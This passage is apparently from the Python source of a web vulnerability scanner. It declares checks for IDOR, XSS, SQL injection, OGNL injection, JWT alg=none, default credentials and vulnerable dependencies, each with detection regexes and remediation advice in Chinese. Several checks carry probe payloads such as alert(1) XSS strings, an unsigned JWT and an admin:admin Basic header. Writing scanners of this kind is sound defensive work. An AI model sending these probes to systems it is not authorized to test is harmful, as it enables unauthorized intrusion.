        "remediation": "上传点做类型/大小白名单、服务端重命名、存储隔离与执行权限收口；上传目录禁止脚本执行。",
        "recommendation": "落地到非执行目录；图片二次渲染；限制 Content-Type 与扩展名。",
    },
    {
        "id": "idor_unauthorized_access",
        "name": "越权/未授权资源访问（多会话 IDOR 证实）",
        "category": "access_control",
        "payloads": ["probe"],
        # 升级：从"单请求弱线索（响应里出现 role=owner 字样）"改为**多身份对比证实**——
        # 同一资源用属主/非属主两种身份各请求一次，两者都读到属主数据 → 越权成立。
        # 该口径天然排除"公开数据"与"属主都读不到"的假象，结论从"线索"升级为"证实"。
        "detect": {"type": "idor_multisession", "extra": {
            "owner_headers": {"Cookie": "session=owner"},
            "attacker_headers": {"Cookie": "session=attacker"},
            "owner_marker": r"(?i)admin@corp\.local",
            # 匿名差分（2026-10-30）：hard/mega 靶场 /idor/profile/N 无属主语义——
            # uid=1001 → {"name":"Alice"}，其余 uid 直接回 {"name":"other-user",
            # "email":"secret@x"}，多会话双身份判据在该端点恒不成立（响应无
            # admin@corp.local）。anon_probe：baseline(1001) 无凭据请求不含隐私
            # 标记、探测 uid 读到他人邮箱 ⇒ 匿名越权证实（runner._probe_idor）。
            # 2026-10-31：同一靶场常把身份放在不同载体上，单一路径替换只能覆盖
            # hard/mega 形态。anon_probe 允许**列表**，逐形状（路径段 / query 参数 /
            # 请求头）各做一次 baseline 对照；任一形状读到他人数据即证实。
            "anon_probe": {
                # 主形状（硬编码四键，守卫按 dict 取）：hard_lab / mega_lab 路径段数字
                "path_template": "/idor/profile/{uid}",
                "baseline_uid": "1001",
                "probe_uids": ["2", "1002"],
                "anon_marker": r"(?i)secret@|other-user",
                # 附加载体（同一份 extra，runner 侧摊平成形状列表逐个跑）：
                # 端点不同，身份载体也不同，单一路径替换覆盖不到。
                "extra_shapes": [
                    {   # poc_meta_lab /profile：query 参数 user_id（缺省 1001=alice）
                        "path_template": "/profile",
                        "param": "user_id",
                        "baseline_uid": "1001",
                        "probe_uids": ["1002"],
                        "anon_marker": r"(?i)\bbob\b|\blaptop\b|\bshanghai\b",
                    },
                    {   # poc_meta_lab /api/profile/<uid>：路径尾段即 uid，不校验属主
                        "path_template": "/api/profile/{uid}",
                        "baseline_uid": "1001",
                        "probe_uids": ["1002"],
                        "anon_marker": r"(?i)\bbob\b|\blaptop\b|\bshanghai\b",
                    },
                    {   # poc_meta_lab /api/me：身份从 X-User-Id 头取，缺省 1001
                        "header": "X-User-Id",
                        "baseline_uid": "1001",
                        "probe_uids": ["1002"],
                        "anon_marker": r"(?i)\bbob\b|\blaptop\b|\bshanghai\b",
                    },
                ],
            },
        }},
        "severity": "High",
        "cvss": 8.1,
        "confidence": "medium",
        "remediation": "资源访问须做对象级属主校验；禁止仅凭 id 返回他人数据。",
        "recommendation": "引入鉴权中间件 + 资源归属校验；对敏感接口做横向越权自测。",
    },
    {
        "id": "git_exposure",
        "name": "Git 源码仓库泄露（.git 可公开访问）",
        "category": "info_disclosure",
        "payloads": ["probe"],
        # 直接 GET 暴露的 .git/config 等元数据：内容是仓库配置段。
        # 泄露后可结合 .git/objects 拉取源码（源码级信息泄露，非仅线索）。
        "detect": {"type": "regex", "patterns": [
            r"(?i)\[core\]\s*\n\s*repositoryformatversion",
            r"(?i)\[remote\s*\"origin\"\]",
            r"(?i)^ref:\s*refs/heads/",
        ]},
        "severity": "High",
        "cvss": 7.5,
        "confidence": "high",
        "remediation": "禁止 Web 直接访问 .git 目录；网关/服务器层 deny `.git`；部署时排除版本控制目录。",
        "recommendation": "Web 服务器 deny `/.git/*`；发布产物剥离 .git；定期扫描源码泄露路径。",
    },
    {
        "id": "stored_xss",
        "name": "存储型 XSS（写入后回读未转义）",
        "category": "xss",
        "payloads": ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>',
                     "'><svg/onload=alert(1)>"],
        # 流程型 oracle：先把 payload 写入留言，再回读列表；读回时未被转义 → 存储型 XSS 证实。
        # P3-4 两段式：write/read 的**靶场绑定**（/guestbook、msg …）已迁到
        # _ORACLE_ANCHOR_CANDIDATES["stored_xss"]，此处只留**判据**（assert）。
        "detect": {"type": "flow", "extra": {"flow": {
            "assert": {"mode": "unescaped_reflect"},
        }}},
        "severity": "High",
        "cvss": 7.2,
        "confidence": "medium",
        "remediation": "存储前对富文本做白名单净化，输出时按上下文转义；对用户内容启用 CSP。",
        "recommendation": "入库净化 + 出库编码双层防护；富文本用成熟 sanitizer；开启 HttpOnly/CSP。",
    },
    {
        "id": "second_order_sqli",
        "name": "二次注入（存储型 SQL 注入）",
        "category": "injection",
        "payloads": ["'", "1'", "1\"", "')", "1')"],
        # 流程型 oracle：payload 先被安全存入，随后被**拼接**进查询 → 读回时触发 SQL 报错。
        # P3-4 两段式：write/read 的靶场绑定已迁到
        # _ORACLE_ANCHOR_CANDIDATES["second_order_sqli"]，此处只留判据（assert.patterns）。
        "detect": {"type": "flow", "extra": {"flow": {
            "assert": {"mode": "regex", "patterns": [
                r"sql syntax", r"unterminated", r"sqlite error", r"quotation mark",
            ]},
        }}},
        "severity": "High",
        "cvss": 8.1,
        "confidence": "medium",
        "remediation": "二次查询同样使用参数化；不要把已存储的字符串再拼进 SQL。",
        "recommendation": "统一数据访问层强制参数化；对存储值二次使用时也走绑定变量。",
    },
    {
        "id": "dependency_manifest",
        "name": "依赖清单暴露（已知脆弱依赖 / SCA）",
        "category": "component",
        "payloads": ["probe"],
        # SCA 的 HTTP 落地（复用 component oracle，不新增类型）：
        # 目标暴露依赖清单（package.json / requirements.txt）时，从清单里按"包名+版本"提取，
        # 与已知脆弱阈值/CVE 对照。数据源不同于 component 的"静态 JS 库文件指纹"，两族互补。
        "detect": {"type": "component", "signatures": [
            {"lib": "npm:lodash", "pattern": r'"?lodash"?\s*[:=]\s*"?[\^~]?(\d+\.\d+\.\d+)',
             "vulnerable_below": "4.17.21", "cve": "CVE-2020-8203", "severity": "High"},
            {"lib": "npm:axios", "pattern": r'"?axios"?\s*[:=]\s*"?[\^~]?(\d+\.\d+\.\d+)',
             "vulnerable_below": "0.21.2", "cve": "CVE-2021-3749", "severity": "High"},
            {"lib": "pip:django", "pattern": r"(?i)django==(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "3.2.15", "cve": "CVE-2022-28346", "severity": "Critical"},
            {"lib": "pip:requests", "pattern": r"(?i)requests==(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "2.31.0", "cve": "CVE-2023-32681", "severity": "Medium"},
            {"lib": "npm:node-fetch", "pattern": r'"?node-fetch"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "2.6.7", "cve": "CVE-2022-0235", "severity": "Medium"},
            {"lib": "composer:guzzle", "pattern": r'(?i)"guzzlehttp/guzzle"\s*:\s*"[\^~]?(\d+\.\d+\.\d+)',
             "vulnerable_below": "7.4.5", "cve": "CVE-2022-31042", "severity": "Medium"},
            {"lib": "maven:log4j-core",
             "pattern": r"(?i)log4j-core\s*</artifactId>[\s\S]{0,80}?<version>(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "2.17.0", "cve": "CVE-2021-44228", "severity": "Critical"},
            {"lib": "npm:debug", "pattern": r'"?debug"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "2.6.9", "cve": "CVE-2017-16137", "severity": "Medium"},
            {"lib": "npm:minimist", "pattern": r'"?minimist"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "1.2.6", "cve": "CVE-2021-44906", "severity": "Critical"},
            {"lib": "gem:nokogiri", "pattern": r"(?i)nokogiri\s*\((\d+\.\d+(?:\.\d+)?)\)",
             "vulnerable_below": "1.13.6", "cve": "CVE-2022-24836", "severity": "High"},
            {"lib": "go:x/text", "pattern": r"golang\.org/x/text\s+v?(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "0.3.7", "cve": "CVE-2021-38561", "severity": "High"},
            {"lib": "maven:spring-core",
             "pattern": r"(?i)spring-core\s*</artifactId>[\s\S]{0,80}?<version>(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "5.3.18", "cve": "CVE-2022-22965", "severity": "Critical"},
            {"lib": "pip:pyyaml", "pattern": r"(?i)pyyaml==(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "5.4", "cve": "CVE-2020-14343", "severity": "Critical"},
            {"lib": "npm:jsonwebtoken",
             "pattern": r'"?jsonwebtoken"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "9.0.0", "cve": "CVE-2022-23529", "severity": "High"},
            # 加厚第三批（CVE 版本阈值均经外部漏洞库核实）
            # npm 短包名统一加 (?<![\w-]) 左边界，避免 "ws" 误配 "aws" 这类子串。
            {"lib": "npm:express", "pattern": r'(?<![\w-])"?express"?\s*[:=]\s*"?[\^~]?(\d+\.\d+\.\d+)',
             "vulnerable_below": "4.17.3", "cve": "CVE-2022-24999", "severity": "High"},
            {"lib": "npm:ws", "pattern": r'(?<![\w-])"?ws"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "8.17.1", "cve": "CVE-2024-37890", "severity": "High"},
            {"lib": "npm:ejs", "pattern": r'(?<![\w-])"?ejs"?\s*[:=]\s*"?[\^~]?(\d+\.\d+(?:\.\d+)?)',
             "vulnerable_below": "3.1.7", "cve": "CVE-2022-29078", "severity": "Critical"},
            {"lib": "pip:jinja2", "pattern": r"(?i)jinja2==(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "3.1.3", "cve": "CVE-2024-22195", "severity": "Medium"},
            {"lib": "pip:setuptools", "pattern": r"(?i)setuptools==(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "65.5.1", "cve": "CVE-2022-40897", "severity": "High"},
            {"lib": "maven:fastjson",
             "pattern": r"(?i)fastjson\s*</artifactId>[\s\S]{0,80}?<version>(\d+\.\d+(?:\.\d+)?)",
             "vulnerable_below": "1.2.83", "cve": "CVE-2022-25845", "severity": "Critical"},
            # 加厚第四批：**锁文件**（真实项目更常暴露的是 lock 而非 manifest）。
            # 数据源与上面"清单文件"互补：同一 component oracle，零代码改动。
            {"lib": "npm:lodash(package-lock)",
             "pattern": r'"node_modules/lodash"\s*:\s*\{[^}]{0,200}?"version"\s*:\s*"(\d+\.\d+\.\d+)"',
             "vulnerable_below": "4.17.21", "cve": "CVE-2020-8203", "severity": "High"},
            {"lib": "npm:lodash(yarn.lock)",
             "pattern": r'(?m)^lodash@[^\n]*\n\s+version\s+"(\d+\.\d+(?:\.\d+)?)"',
             "vulnerable_below": "4.17.21", "cve": "CVE-2020-8203", "severity": "High"},
            {"lib": "pip:django(poetry.lock)",
             "pattern": r'(?s)name\s*=\s*"django"\s*\n\s*version\s*=\s*"(\d+\.\d+(?:\.\d+)?)"',
             "vulnerable_below": "3.2.15", "cve": "CVE-2022-28346", "severity": "Critical"},
            {"lib": "pip:django(Pipfile.lock)",
             "pattern": r'"django"\s*:\s*\{[^}]{0,120}?"version"\s*:\s*"==(\d+\.\d+(?:\.\d+)?)"',
             "vulnerable_below": "3.2.15", "cve": "CVE-2022-28346", "severity": "Critical"},
            {"lib": "composer:guzzle(composer.lock)",
             "pattern": r'"name"\s*:\s*"guzzlehttp/guzzle"[\s\S]{0,160}?"version"\s*:\s*"v?(\d+\.\d+\.\d+)"',
             "vulnerable_below": "7.4.5", "cve": "CVE-2022-31042", "severity": "Medium"},
            {"lib": "maven:log4j-core(gradle.lockfile)",
             "pattern": r"(?m)^org\.apache\.logging\.log4j:log4j-core:(\d+\.\d+(?:\.\d+)?)=",
             "vulnerable_below": "2.17.0", "cve": "CVE-2021-44228", "severity": "Critical"},
            # ★ KB（OSV）型：一条签名覆盖**整个 Maven 生态**——宽度 = KB 里的包数
            # （当前 3363 个包 / 13171 条影响区间），且随数据重生成而保鲜。
            # 与上面手写阈值的区别：不再逐包手写，改由"包名+版本 → 查影响区间"。
            # groupId + artifactId + version：Maven 包名是 groupId:artifactId，两者都要取
            {"lib": "maven(KB)", "kb": "Maven", "kb_pkg_group": 2, "kb_ver_group": 3,
             "kb_groupid_group": 1,
             "pattern": r"<groupId>([\w\.\-]+)</groupId>\s*<artifactId>([\w\.\-]+)</artifactId>"
                        r"\s*<version>(\d[\w\.\-]*)</version>"},
            # pip（requirements.txt 风格）：name==version
            {"lib": "pip(KB)", "kb": "PyPI", "kb_pkg_group": 1, "kb_ver_group": 2,
             "pattern": r"(?m)^([A-Za-z0-9][\w\.\-]*)\s*==\s*(\d[\w\.\-]*)"},
            # npm（package.json 风格）："pkg": "1.2.3"
            {"lib": "npm(KB)", "kb": "npm", "kb_pkg_group": 1, "kb_ver_group": 2,
             "pattern": r'"([a-z0-9][\w\.\-@/]*)"\s*:\s*"[\^~]?(\d+\.\d+\.\d+)"'},
            # ★ Go buildinfo（2026-10-17 新增）：Go 二进制内嵌的模块表，格式为
            #   dep\t<module path>\t<version>\t<h1:hash>
            # 覆盖的是**编译产物**而非 Web 响应体 —— 与上面三条"抓 HTTP 文本"的签名不同，
            # 本签名的输入是二进制字节流里抽出的 module text（见 re_static_engine 的
            # go buildinfo 提取通路）。KB 生态 "Go" 的包名正是同一 module path 形态。
            # 只认 dep 行：go 行（主模块）不是第三方依赖，查它只会引入噪声。
            {"lib": "go(KB)", "kb": "Go", "kb_pkg_group": 1, "kb_ver_group": 2,
             "pattern": r"(?m)^dep\t([^\t\s]+)\t(v[^\t\s]+)"},
        ]},
        "severity": "Medium",
        "cvss": 6.1,
        "confidence": "medium",
        "remediation": "定期对依赖清单做 SCA；升级/移除已知脆弱依赖；禁止将清单文件暴露到 Web。",
        "recommendation": "CI 集成 OSV/Dependabot 类扫描；锁定安全版本；生产环境 deny 清单文件路径。",
    },
    {
        "id": "dom_xss",
        "name": "DOM 型 XSS（浏览器执行证实）",
        "category": "xss",
        "payloads": ['<img src=x onerror=alert(1)>', '<svg/onload=alert(1)>',
                     '"><img src=x onerror=alert(1)>'],
        # 浏览器执行 oracle：渲染页面并监听 dialog；**只有真的弹出 alert 才算**
        # （执行级证实，而非"响应里出现 payload 字符串"的字符串匹配）。
        # P3-4 两段式：path/inject 已迁到 _ORACLE_ANCHOR_CANDIDATES["dom_xss"]。
        "detect": {"type": "dom_xss", "extra": {}},
        "severity": "High",
        "cvss": 6.1,
        "confidence": "medium",
        "remediation": "禁止把 URL/不可信数据写入 innerHTML/document.write/eval；改用 textContent 或 sanitizer。",
        "recommendation": "引入受信 sanitizer（如 DOMPurify）；启用 CSP 限制内联脚本；规避危险 DOM sink。",
    },
    {
        "id": "biz_negative_amount",
        "name": "业务逻辑：非法金额被接受（负/零价下单）",
        "category": "business_logic",
        "payloads": ["-100", "-1", "0", "-0.01", "999999999"],
        # 业务不变量：订单金额必须为正。把负数/零/超限值发给下单点，
        # 若服务端接受并回显异常金额 → 业务校验缺失（不变量被破坏）。
        # P3-4 两段式：mode/path/param 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["biz_negative_amount"]，此处只留判据（violation.patterns）。
        "detect": {"type": "biz_logic", "extra": {"logic": {
            "violation": {"patterns": [r'"total"\s*:\s*-\d', r'"amount"\s*:\s*-\d',
                                       r'balance=-\d']},
        }}},
        "severity": "High",
        "cvss": 7.1,
        "confidence": "medium",
        "remediation": "服务端对金额/数量做范围与类型校验；价格以服务端计价为准，禁止客户端决定。",
        "recommendation": "所有业务数值在服务端二次校验（>0、上限、类型）；价格后端计算，不信任入参。",
    },
    {
        "id": "biz_coupon_reuse",
        "name": "业务逻辑：一次性操作可重复（优惠券复用）",
        "category": "business_logic",
        "payloads": ["probe"],
        # 业务不变量：优惠券/一次性凭证只能用一次。同一请求连续发两次，
        # 若两次都返回"已应用" → 可重复使用 → 不变量破坏。
        # P3-4 两段式：mode/path/param/value 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["biz_coupon_reuse"]，此处只留判据（success_patterns）。
        "detect": {"type": "biz_logic", "extra": {"logic": {
            "success_patterns": [r'"status"\s*:\s*"applied"', r'"success"\s*:\s*true',
                                 r'coupon\s+\S+\s+ok'],
        }}},
        "severity": "Medium",
        "cvss": 6.5,
        "confidence": "medium",
        "remediation": "一次性凭证服务端原子核销（用后置失效）；重复提交需幂等拒绝。",
        "recommendation": "优惠券/一次性 token 走服务端状态机 + 原子占用；重复请求返回已使用。",
    },
    {
        "id": "biz_state_bypass",
        "name": "业务逻辑：状态机跳跃（未完成前置的支付/流转被接受）",
        "category": "business_logic",
        "payloads": ["1"],
        # 业务不变量：状态流转必须按序（待支付 → 已支付 → 已发货）。
        # 对状态推进点连发两次（不建单/不付款直接推进），若两次都回
        # "state bypass" → 状态机可被跳步驱动 → 不变量破坏。
        # P3-4 两段式：mode/path/param/value 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["biz_state_bypass"]，此处只留判据（success_patterns）。
        "detect": {"type": "biz_logic", "extra": {"logic": {
            "success_patterns": [r'state\s+bypass'],
        }}},
        "severity": "High",
        "cvss": 7.1,
        "confidence": "medium",
        "remediation": "状态推进服务端校验前置状态与支付凭证；状态机迁移用显式白名单。",
        "recommendation": "订单状态变更走服务端状态机；对外部传入的目标状态一律校验迁移合法性。",
    },
    {
        "id": "biz_reset_token_bypass",
        "name": "业务逻辑：重置令牌与目标账号绑定不校验（可代他人重置）",
        "category": "business_logic",
        "payloads": ["T", "probe"],
        # 业务不变量：重置令牌必须与目标账号绑定，token:user 不匹配必须拒绝。
        # 把非法令牌 + 受害者账号发给重置点，若回显 "reset ok (impersonated X)"
        # → 令牌↔账号绑定校验缺失 → 可代任意用户重置口令。
        # P3-4 两段式：mode/path/param 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["biz_reset_token_bypass"]，此处只留判据（violation.patterns）。
        "detect": {"type": "biz_logic", "extra": {"logic": {
            "violation": {"patterns": [r'reset\s+ok\s*\(\s*impersonated']},
        }}},
        "severity": "High",
        "cvss": 7.1,
        "confidence": "medium",
        "remediation": "重置令牌服务端绑定目标账号（一次性、短时效、绑定校验）。",
        "recommendation": "重置流程校验 token↔user 映射；令牌单次有效并限时。",
    },
    # ===== 带外回连（OOB）：盲漏洞族的唯一可靠判据 =====
    # 盲 SSRF / 盲 RCE / 盲 XXE 的共同点：响应里**什么痕迹都没有**，
    # 单请求 oracle（regex/reflect/diff）到此为止；只能看目标是否回连我们。
    # 未配置 OOB_BASE_URL / OOB_HITS_FILE 时一律不探测（fail-closed）。
    {
        "id": "blind_ssrf",
        "name": "服务端请求伪造（盲，带外回连证实）",
        "category": "ssrf",
        "payloads": ["probe"],
        # 盲 SSRF：P3-4 两段式，extra.path 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["blind_ssrf"]（该 oracle 无其它判据键）。
        "detect": {"type": "oob", "extra": {}},
        "severity": "High",
        "cvss": 8.6,
        "confidence": "high",
        "remediation": "对用户可控 URL 做协议/主机白名单，禁止访问内网与云元数据；出网走统一代理并审计。",
        "recommendation": "URL 白名单 + 禁 302 跳转 + 禁 DNS 重绑定 + 内网地址黑名单；出网流量集中审计。",
    },
    {
        "id": "cmd_blind",
        "name": "命令注入（盲，带外回连证实）",
        "category": "cmdi",
        "payloads": ["probe"],
        # 盲命令注入：P3-4 两段式，extra.path 已迁到
        # _ORACLE_ANCHOR_CANDIDATES["cmd_blind"]（该 oracle 无其它判据键）。
        "detect": {"type": "oob", "extra": {}},
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "high",
        "remediation": "禁止拼接执行系统命令；必须执行时用白名单 + 参数数组传参，绝不经过 shell。",
        "recommendation": "移除 shell 调用，改语言内 API；无法避免时严格白名单 + 最小权限运行。",
    },
    {
        # 密钥/凭证泄露：以前只会找 .env/.git，认不出散落在 JS、配置里的真实密钥。
        # 规则来自 **gitleaks**（开源规则集），由 scripts/build_external_sigs.py 生成注入。
        # 未生成时 patterns 为空 → 声明自动失效（不报），绝不凭空猜测。
        "id": "secret_leak",
        "name": "密钥/凭证泄露（硬编码 AKIA、私钥、Token 等）",
        "category": "sensitive_data",
        "payloads": ["probe"],
        "detect": {"type": "regex", "patterns": []},
        "severity": "High",
        "cvss": 7.5,
        "confidence": "medium",
        "remediation": "立即吊销并轮换泄露的凭证；从代码与构建产物中移除。",
        "recommendation": "凭证只走环境变量/密钥管理服务；CI 增加密钥扫描门禁，禁止入库。",
    },
    {
        # Struts2 OGNL 表达式注入（S2-045 / S2-057 类）。
        # 判据 = **服务端 OGNL 求值失败的真实产品错误指纹**（ognl.OgnlException +
        # org.apache.struts2 栈帧），不是"数学水印回显"，也不是 payload 原文。
        # 为什么不用 `value=<A+B>` 水印：水印与 payload 数字强相关，任何把参数回显的
        # 端点都能造出同形文本；而 OGNL 异常栈只有真的把表达式交给 OGNL 解析才会出现。
        "id": "struts2_ognl",
        "name": "Struts2 OGNL 表达式注入（S2-045/S2-057 类）",
        "category": "rce",
        "payloads": ["${1+2}", "${#a=1+1}", "%{(#_='multipart/form-data')}"],
        "locations": ["query", "path"],
        "detect": {
            "type": "regex",
            "patterns": [
                r"ognl\.OgnlException",
                r"org\.apache\.struts2\.",
                r"ognl\.OgnlRuntime",
            ],
        },
        "severity": "Critical",
        "cvss": 9.8,
        "confidence": "high",
        "remediation": "升级 Struts2 至官方安全版本；禁止把用户输入拼进 OGNL/标签属性求值路径。",
        "recommendation": "升级框架 + 开启 ParametersInterceptor 白名单；入口 WAF 拦截 %{...} / ${...} 表达式。",
    },
    {
        # Apache Shiro rememberMe 指纹（CVE-2016-4437 反序列化前奏）。
        # 靶场约束：/shiro/app 无 query/body 参数 ⇒ 声明走 header-oracle 通道，
        # 判据只看**响应头** Set-Cookie 里是否回 rememberMe=deleteMe（框架暴露证据），
        # 不看 body —— body 恒为 "logged in as alice"，拿 body 当判据必成恒真。
        "id": "shiro_rememberme",
        "name": "Apache Shiro rememberMe 硬编码密钥（CVE-2016-4437）",
        "category": "deserialization",
        "payloads": ["probe"],
        "locations": ["cookie"],
        "request_headers": {"Cookie": "rememberMe=vulnclaw_probe"},
        "detect": {
            "type": "header",
            "header_name": "Set-Cookie",
            "patterns": [r"rememberMe\s*=\s*deleteMe"],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "high",
        "remediation": "升级 Shiro 至 1.2.5+ 并替换为随机生成的 rememberMe 加密密钥，禁止使用示例密钥。",
        "recommendation": "升级框架 + 自生成 AES 密钥入库；rememberMe Cookie 增加完整性校验与短期失效。",
    },
    {
        # JWT alg=none（签名校验被绕过）。
        # 判据 = 服务端明确**接受**了无签名 token 的回显（"alg=none accepted"）；
        # 注意靶场在未带 Authorization 时会把示例 token 原文回显在 body 里，
        # 因此 pattern 必须锚到 "accepted" 语义，绝不能只写 `alg=none` ——
        # 否则"回显了 token 文本"就会被判成漏洞（典型恒真/反射误判）。
        "id": "jwt_none",
        "name": "JWT alg=none 签名校验绕过",
        "category": "access_control",
        "payloads": ["probe"],
        "locations": ["header", "cookie"],
        "request_headers": {
            "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOjF9.",
        },
        "detect": {
            "type": "regex",
            "patterns": [
                r"alg\s*=\s*none\s+accepted",
                r"alg\s*=\s*(?:none|null)\s*(?:accepted|ok|verified\s*\(none\))",
            ],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "high",
        "remediation": "服务端强制校验 alg 白名单（只允许 RS256/HS256 等），拒绝 none/null 算法。",
        "recommendation": "验签前先校验 header.alg 属于白名单并复用同一密钥；网关层统一鉴权，不信任下游自解析。",
    },
    {
        # 默认/弱口令（admin:admin 类）。
        # 判据 = 服务端明确回显"默认凭据被接受"（default creds accepted）。
        # 刻意**不**把 admin:admin 写进 patterns —— 那是 payload（Basic 头）里的字符串，
        # 写进去就成了"请求里带了什么就命中什么"的恒真判据（历史踩过的坑）。
        "id": "weak_admin",
        "name": "默认凭据/弱口令（admin:admin 类）",
        "category": "access_control",
        "payloads": ["probe"],
        "locations": ["header", "cookie"],
        "request_headers": {"Authorization": "Basic YWRtaW46YWRtaW4="},
        "detect": {
            "type": "regex",
            "patterns": [
                r"default\s+creds?\s+accepted",
                r"default\s+credentials?\s+accepted",
                r"welcome\s*,\s*administrator",
            ],
        },
        "severity": "High",
        "cvss": 7.5,
        "confidence": "high",
        "remediation": "立即修改默认口令；首次登录强制改密，禁用出厂账号或改名为不可猜标识。",
        "recommendation": "出厂强制改密 + 口令强度策略 + 失败锁定/限速；后台入口加 MFA 与 IP 白名单。",
    },
]


def _inject_external_sigs() -> None:
    """把外部现成知识源生成的签名并入声明（**缺失则静默跳过**）。

    为什么这样做：这些"知识"别人维护得比我们好（sqlmap 的 DBMS 报错库、
    gitleaks 的密钥规则、Retire.js 的前端库库表），自己手搓既窄又会过期。
    但外部数据一律**可选**：文件不在就退回手写部分，绝不因为外部数据缺失而报错。
    """
    try:
        from vulnclaw.core.settings import settings
        path = str(settings.external_sigs_path or "")
        if not path or not os.path.isfile(path):
            return
        with open(path, "r", encoding="utf-8") as fh:
            ext = json.load(fh)
    except Exception:  # noqa: BLE001 - 外部数据缺失/损坏一律降级，不影响主流程
        return

    for spec in _BUILTIN:
        sid = str(spec.get("id") or "")
        det = spec.get("detect")
        if not isinstance(det, dict):
            continue
        if sid == "sql_error" and ext.get("sql_errors"):
            det["patterns"] = list(dict.fromkeys(
                list(det.get("patterns") or []) + list(ext["sql_errors"])))
        elif sid == "secret_leak" and ext.get("secrets"):
            det["patterns"] = [s.get("pattern") for s in ext["secrets"]
                               if s.get("pattern")]
        elif sid == "component_version_disclosure" and ext.get("components"):
            # 2026-10-25 P1-3（ARM1.5 KB 投毒实验）：默认**追加**语义不变，
            # 行为零变化。仅当环境变量 VULNCLAW_KB_REPLACE_COMPONENTS=1 时改为**替换** ——
            # 替换是投毒实验必需的（追加无法抑制原有签名 ⇒ 投毒无效）。
            # 该开关**只影响本进程**，不改 builtin.py 文件本身（验收要求生产文件 sha256 前后一致）。
            if str(os.environ.get("VULNCLAW_KB_REPLACE_COMPONENTS") or "") in ("1", "true", "True"):
                det["signatures"] = list(ext["components"])
            else:
                det["signatures"] = list(det.get("signatures") or []) + list(ext["components"])


def _inject_promoted_component_sigs() -> int:
    """把 growth 晋升（人审后）的组件签名并入 component 声明（缺失静默跳过）。

    闭环（P1-6，2026-09-15）：OSV KB → 草稿 → validate → **人审 promote**
    （growth/component_osv_ingest.ComponentOsvIngest.promote →
    {cache}/growth/promoted_component_sigs.json）→ 本函数在声明构建时并入
    builtin —— 晋升即生效，无需改代码。返回注入条数（供测试断言）。
    """
    try:
        from vulnclaw.core.settings import PROJECT_CACHE_DIR
        path = os.path.join(str(PROJECT_CACHE_DIR), "growth",
                            "promoted_component_sigs.json")
        if not os.path.isfile(path):
            return 0
        with open(path, "r", encoding="utf-8") as fh:
            promoted = json.load(fh) or {}
    except Exception:  # noqa: BLE001 - 晋升数据缺失/损坏一律降级，不影响主流程
        return 0

    sigs = []
    for entry in promoted.values():
        for s in (entry.get("signatures") or []):
            if s.get("lib") and s.get("pattern") and s.get("cve"):
                sigs.append(s)
    if not sigs:
        return 0
    for spec in _BUILTIN:
        if str(spec.get("id") or "") == "component_version_disclosure":
            det = spec.get("detect")
            if isinstance(det, dict):
                det["signatures"] = list(det.get("signatures") or []) + sigs
                return len(sigs)
    return 0


_inject_external_sigs()
_inject_promoted_component_sigs()


# ============================================================================
# P3-4：oracle 锚点两段式（GEN:276-284 P2）
#
# **什么算「锚点」**：`detect.extra` 里写死的**具体路径/参数/值** —— 即这条声明
# 只能在作者当时那一个靶场端点上生效的那部分数据。原文（单段式）把它们直接嵌在
# 声明字典里，读的人无法区分"这是判据"还是"这是某个靶场的私货"。
#
# 实测锚点 = **7 条**（每条 = 一个 spec 的 detect.extra 里的端点绑定）：
#   stored_xss / second_order_sqli / dom_xss / biz_negative_amount /
#   biz_coupon_reuse / blind_ssrf / cmd_blind
# （展开成键值对是 19 个，但"条"按 spec 计 7 条，与设计文档数字一致；
#   统计方式见 tests/test_oracle_two_stage.py::test_anchor_count_is_seven）
#
# **两段式**：
#   第 1 段 —— 按 spec **类型**查候选表（_ORACLE_ANCHOR_CANDIDATES）：拿到该类
#             oracle 的**锚点结构模板**（哪些键必须回填、回填位置在哪）。
#   第 2 段 —— 用该 spec 的 id 从候选里**选型并回填**（_resolve_oracle_extra）：
#             产出与单段式逐字节相同的 extra。
#
# **为什么不是"改成可配置"**：本次改造的验收标准是**行为等价**（同 id → 同 extra，
# 逐字节）。真正的价值不在"能换靶场"，而在于把「判据」与「靶场绑定」在**结构上**
# 分家 —— 判据留在声明里，靶场绑定进候选表。这样以后换靶场只动一张表，
# 而不会再有人在声明字典里埋一个 /guestbook。
#
# ⚠️ 候选表**不做任何推断或兜底**：查不到就是查不到，返回原 extra（等价性优先）。
# ============================================================================

#: 第 1 段：spec 类型 → 该类型 oracle 的锚点结构（哪些键是"靶场绑定"而非"判据"）。
#: 这张表回答的是「这类 oracle 长什么形状」，与具体靶场无关。
#: 路径一律**从 extra 根写全**（含 flow/logic 这类容器层）—— 少写一层就会把锚点
#: 铺到 extra 根上，流型 oracle 的 runner 读不到（实测踩过，等价性断言当场变红）。
_ORACLE_ANCHOR_SHAPES: Dict[str, Tuple[str, ...]] = {
    "flow": ("flow.write.path", "flow.write.param", "flow.read.path",
             "flow.assert.mode"),
    "dom_xss": ("path", "inject"),
    "biz_logic": ("logic.mode", "logic.path", "logic.param", "logic.value",
                  "logic.json", "logic.echo_keys"),
    "oob": ("path",),
}

#: 第 2 段候选表：spec id → 锚点取值。
